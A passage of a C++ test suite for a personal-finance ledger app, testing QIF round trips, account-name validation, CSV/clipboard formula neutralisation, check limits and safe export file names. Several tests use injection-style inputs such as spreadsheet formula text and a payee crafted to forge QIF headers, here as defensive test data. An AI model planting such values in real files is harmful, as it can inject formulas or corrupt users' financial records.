        std::string catName = "C" + std::to_string(i) + text(4);
        for (auto& c : catName)
            if (c == ':' || c == '\n' || c == '\r' || c == '\t' || c == '\v' || c == '\f' || c == '\0') c = '_';
        Id cat = l.ensureAccount("Expenses:" + catName, AccountType::Expense);
        Transaction t;
        t.date = Date(20260101).addDays(i);
        t.payee = "P" + std::to_string(i) + text(6);
        t.memo = "M" + text(5);
        int64_t c = 100 + i;
        total += c;
        t.splits = {{0, 0, chk, Money(-c)}, {0, 0, cat, Money(c)}};
        l.addTransaction(t);
        sent.emplace_back(t.payee, t.memo);
    }
    auto q = exportQif(l);
    Ledger back(":memory:");
    auto path = (std::filesystem::temp_directory_path() / "tf_qif_property.qif").string();
    writeFile(path, q.text);
    auto r = importQifFile(back, path);
    CHECK(r.transactionsCreated == 60);
    auto* bc = back.findAccount("Assets:Checking");
    REQUIRE(bc);
    CHECK(back.balance(bc->id).cents == -total);
    // nothing became a transfer: only the one register account
    int registers = 0;
    for (auto& a : back.accounts())
        if (a.parentId != kNoId && (a.type == AccountType::Asset || a.type == AccountType::Liability)) ++registers;
    CHECK(registers == 1);
    // every category came back as its own category (none merged, none became a class split)
    std::set<Id> cats;
    for (auto& a : back.accounts())
        if (a.type == AccountType::Expense && a.name.size() > 1 && a.name[0] == 'C' && std::isdigit(static_cast<unsigned char>(a.name[1])))
            cats.insert(a.id);
    CHECK(cats.size() == 60);
    auto txns = back.transactions(Date(20260101), Date(20261231));
    REQUIRE(txns.size() == 60);
    for (size_t i = 0; i < txns.size(); ++i) {
        INFO(i);
        CHECK(txns[i].payee == expectText(sent[i].first));
        CHECK(txns[i].memo == expectText(sent[i].second));
        CHECK(txns[i].splits.size() == 2);
    }
}

TEST_CASE("Account names: characters QIF gives a meaning are refused at creation") {
    Ledger l(":memory:");
    Id exp = l.findAccount("Expenses")->id;
    for (const char* n : {"Food/Dining", "[Savings]", "a|b", "x]"}) {
        INFO(n);
        CHECK(validateAccountName(l, exp, n, kNoId).find("can't contain") != std::string::npos);
    }
    for (std::string n : {std::string("a\nb"), std::string("a\rb"), std::string("a\vb"), std::string("a\fb"), std::string("a\0b", 3),
                          std::string("a\xC2\x85" "b"), std::string("a\xE2\x80\xA8" "b"), std::string("a\xE2\x80\xA9" "b"), std::string("a\x1A" "b"), std::string("a\x7F" "b"),
                          std::string("a\xC2\x9B" "b")}) {
        INFO(n);
        CHECK(validateAccountName(l, exp, n, kNoId) == "A name can't contain a line break or control character.");
    }
    CHECK(validateAccountName(l, exp, "Caf\xC3\xA9", kNoId).empty());
    CHECK(validateAccountName(l, exp, "Food & Dining", kNoId).empty());
}

TEST_CASE("QIF round trip: payee x U+2028 ^ CR LF !Type:Bank is one record") {
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    Id cat = l.ensureAccount("Expenses:Food", AccountType::Expense);
    Transaction t;
    t.date = Date(20260105);
    t.payee = "x\xE2\x80\xA8^\r\n!Type:Bank";
    t.splits = {{0, 0, chk, Money(-500)}, {0, 0, cat, Money(500)}};
    l.addTransaction(t);
    auto q = exportQif(l);
    // the payee forges no header line and no record end: exactly the lines of a plain payee
    auto headers = [](const std::string& text) {
        size_t n = 0;
        for (auto& line : qifLines(text))
            if (!line.empty() && (line[0] == '!' || line[0] == '^')) ++n;
        return n;
    };
    Ledger plain(":memory:");
    Id pchk = plain.ensureAccount("Assets:Checking", AccountType::Asset);
    Id pcat = plain.ensureAccount("Expenses:Food", AccountType::Expense);
    Transaction pt = t;
    pt.payee = "x";
    pt.splits = {{0, 0, pchk, Money(-500)}, {0, 0, pcat, Money(500)}};
    plain.addTransaction(pt);
    CHECK(headers(q.text) == headers(exportQif(plain).text));
    CHECK(qifLines(q.text).size() == qifLines(exportQif(plain).text).size());
    Ledger back(":memory:");
    auto path = (std::filesystem::temp_directory_path() / "tf_qif_u2028.qif").string();
    writeFile(path, q.text);
    auto r = importQifFile(back, path);
    std::filesystem::remove(path);
    CHECK(r.transactionsCreated == 1);
    CHECK(back.transactionCount() == 1);
    auto txns = back.transactions(Date(20260101), Date(20261231));
    REQUIRE(txns.size() == 1);
    CHECK(txns[0].payee == "x ^ !Type:Bank");
    CHECK(txns[0].splits.size() == 2);
    auto* food = back.findAccount("Expenses:Food");
    REQUIRE(food);
    CHECK(back.balance(food->id).cents == 500);
}

TEST_CASE("CSV: formula text neutralized after spaces and tabs, in the clipboard copy too; numbers, dates and IDs untouched") {
    CHECK(csvSafeText("\nx") == "'\nx");
    CHECK(csvSafeText(" \t=1") == "' \t=1");
    CHECK(csvSafeText("   -x") == "'   -x");
    CHECK(csvSafeText("a=1") == "a=1");
    CHECK(csvSafeText("-") == "'-");
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    Id cat = l.ensureAccount("Expenses:Food", AccountType::Expense);
    Transaction t;
    t.date = Date(20260105);
    t.num = "+1";
    t.payee = "=HYPERLINK(\"x\")";
    t.memo = "  @m";
    t.splits = {{0, 0, chk, Money(-1234)}, {0, 0, cat, Money(1234)}};
    l.addTransaction(t);
    // the clipboard copy: the same document as tab-separated text, no BOM
    CsvOptions clip;
    clip.delimiter = '\t';
    clip.bom = false;
    for (bool rawNumbers : {false, true}) {
        INFO(rawNumbers);
        clip.rawNumbers = rawNumbers;
        auto tsv = toCsv(docFromRegister(l, chk), clip);
        CHECK(tsv.find("\t\"'=HYPERLINK(\"\"x\"\")\"") != std::string::npos);
        CHECK(tsv.find("'+1") != std::string::npos);
        CHECK(tsv.find("'  @m") != std::string::npos);
        CHECK(tsv.find("-12.34") != std::string::npos);
        CHECK(tsv.find("'-12.34") == std::string::npos);
        CHECK(tsv.find(rawNumbers ? "2026-01-05" : "01/05/2026") != std::string::npos);
        CHECK(tsv.find("'2026") == std::string::npos);
        CHECK(tsv.find("'01/05") == std::string::npos);
    }
    // every split: the transaction ID column is a number, never prefixed
    auto csv = bookSplitsCsv(l, CsvOptions{});
    CHECK(csv.find(",'+1,") != std::string::npos);
    CHECK(csv.find("," + std::to_string(l.transactions().front().id) + ",") != std::string::npos);
    CHECK(csv.find(",-12.34,") != std::string::npos);
}

TEST_CASE("Tax summary copy: a category label is one quoted, neutralized cell") {
    // what CategoryDialogs' Copy does with each label
    auto cell = [](const std::string& label) { return csvField(csvSafeText(label), '\t'); };
    CHECK(cell("Expenses:Food") == "Expenses:Food");
    CHECK(cell("=1+1") == "'=1+1");
    CHECK(cell("-cmd\tforged") == "\"'-cmd\tforged\"");
    CHECK(cell("a\nForm\tLine") == "\"a\nForm\tLine\"");
    CHECK(cell("@x\r\n=y") == "\"'@x\r\n=y\"");
}

TEST_CASE("Checks: amounts over the maximum are refused before printing") {
    CHECK(checkAmountProblem(Money(1)).empty());
    CHECK(checkAmountProblem(Money(kMaxCheckCents)).empty());
    CHECK_FALSE(checkAmountProblem(Money(kMaxCheckCents + 1)).empty());
    CHECK_FALSE(checkAmountProblem(Money(INT64_MAX)).empty());
    CHECK_FALSE(checkAmountProblem(Money(INT64_MIN)).empty());
    CHECK_FALSE(checkAmountProblem(Money(0)).empty());
    CHECK(amountInWords(Money(kMaxCheckCents)) == "One billion and 00/100");
    CheckItem it;
    it.payee = "Big";
    it.amount = Money(kMaxCheckCents + 1);
    CHECK_THROWS(checksPdf({it}, 1001, CheckSettings{}, CheckDraw{}));
    it.amount = Money(12345);
    CHECK(checksPdf({it}, 1001, CheckSettings{}, CheckDraw{}).rfind("%PDF", 0) == 0);
    // abs never overflows
    CHECK(Money(INT64_MIN).abs().cents == INT64_MAX);
    CHECK(Money(-5).abs().cents == 5);
    CHECK(checkFigures(Money(INT64_MIN)).find('-') == std::string::npos);
}

TEST_CASE("Printing: control characters print as spaces, as in the PDF") {
    CHECK(toWinAnsi("a\tb\rc\nd\x08" "e\x1B" "f\x7F" "g") == "a b c d e f g");
    CHECK(toWinAnsi(std::string("x\0y", 3)) == "x y");
    CHECK(toWinAnsi("Caf\xC3\xA9 \xE2\x80\x94 1") == "Caf\xE9 \x97 1");
    CHECK(toWinAnsi("\xC2\x85") == "?");  // NEL: not a WinAnsi character
    for (unsigned char b : toWinAnsi("pay\r\x0B\x0C\x1A to"))
        CHECK((b >= 0x20 && b != 0x7F));
    // widths count them as spaces too: the layout and the drawing agree
    CHECK(textWidth("a\tb", Face::Regular, 10) == textWidth("a b", Face::Regular, 10));
}

TEST_CASE("Export file names: every reserved device name, with any extension") {
    for (const char* n : {"CON", "prn", "Aux", "NUL", "com1", "COM9", "lpt1", "LPT9", "con.csv", "nul.tar.gz", "Com1 .pdf", "conin$", "CONOUT$.txt",
                          "com\xC2\xB9", "LPT\xC2\xB3.csv"}) {
        INFO(n);
        auto stem = safeFileStem(n);
        CHECK(stem.front() == '_');
    }
    for (const char* n : {"Console", "com10", "lpt", "nullable", "com1 transactions", "auxiliary.csv"}) {
        INFO(n);
        CHECK(safeFileStem(n).front() != '_');
    }
}
